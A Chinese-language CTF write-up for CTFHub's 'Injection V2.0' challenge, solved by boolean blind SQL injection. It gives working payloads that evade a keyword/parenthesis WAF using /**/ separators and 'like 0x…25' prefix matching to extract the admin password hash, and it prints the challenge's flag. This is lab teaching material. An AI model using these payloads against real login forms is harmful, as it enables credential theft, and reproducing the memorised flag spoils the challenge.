---
layout: null
---

### 题目名称：Injection V2.0

题目来源：CTFHub（原题：2017-赛客夏令营-Web-Injection V2.0）

题目类别：Web

题目描述：

页面只有一个登录表单，POST 到 index.php，字段名是 user 和 pass。

```html
<h1>登陆</h1>
<form action="index.php" method="post">
    用户名:<input type="text" name="user"></br>
    密 码 :<input type="text" name="pass"></br>
    <input type="submit">
</form>
```

### 解题思路

这是 injection 那道题的续作，V1 是直接 union select 拖库，V2 加了 WAF。输入带空格包着的 or、&&、-- 会直接回 Hack!。

但注入本身是通的：输入 admin'/**/and/**/1=1# 和 1=2 会返回两种不同的提示，1=1 回「密码错误」，1=2 回「用户不存在」。这两个提示就是布尔盲注的判据——密码错误说明查到了这个用户，用户不存在说明没查到。

继续摸 WAF 的边界，发现它拦的是空格包着的关键字和左括号，所以 ascii()、substr()、length()、database() 这些带括号的函数全用不了。最后找到不用括号的写法：column like 0x<十六进制前缀>25，其中 0x25 就是百分号，这样就能做前缀匹配。

先用它试列名，password like 0x25 和 username like 0x25 都返回真，说明列名就是 password 和 username。然后逐字符跑前缀，把 admin 的 password 提出来，是一位 32 位的 md5。拿这个 hash 直接当密码登录，页面首行就返回了 flag。

### 详细步骤

1. 打开页面，是一个登录表单，字段 user 和 pass

2. 随便提交一个存在的和不存在的用户名，响应不同

    ```
    admin  + 任意密码   →  密码错误
    adminx + 任意密码   →  用户不存在
    ```

    这两个提示就是盲注的判据

3. 试注入，先用空格的写法确认 WAF 拦截

    ```
    admin or 1=1        →  Hack!
    admin' && 1=1#      →  Hack!
    admin'-- -          →  Hack!
    ```

4. 换 /**/ 分隔，注入生效

    ```
    admin'/**/and/**/1=1#   →  密码错误（真）
    admin'/**/and/**/1=2#   →  用户不存在（假）
    ```

5. 摸清 WAF 还拦什么：凡是带左括号的都被拦

    ```
    ascii(substr(database(),1,1))=99   →  Hack!
    length(database())=6               →  Hack!
    (select 1 from users)              →  Hack!
    ```

    所以函数全不能用，得找不用括号的写法

6. 用 like 加十六进制做前缀匹配，0x25 就是百分号

    ```
    admin'/**/and/**/password/**/like/**/0x25#   →  真
    admin'/**/and/**/pass/**/like/**/0x25#       →  假
    admin'/**/and/**/username/**/like/**/0x25#   →  真
    ```

    由此确认列名是 username 和 password

7. 逐字符跑前缀，字符集只用 0-9a-f，把 admin 的 password 提出来

    ```
    admin'/**/and/**/password/**/like/**/0x<已提取前缀><下一个字符>25#
    ```

    跑出来是：

    ```
    3c95731a0d47de615eddeb401a08a016
    ```

8. 拿这个 hash 直接当密码登录

    ```
    user=admin&pass=3c95731a0d47de615eddeb401a08a016
    ```

    页面首行返回 ctfhub{e667ac90dea6b23525c8774f}，获得flag

### Payload

```
user=admin&pass=3c95731a0d47de615eddeb401a08a016
```

（盲注阶段用的是 `admin'/**/and/**/password/**/like/**/0x<hex>25#`）

### flag

ctfhub{e667ac90dea6b23525c8774f}

### 总结&反思
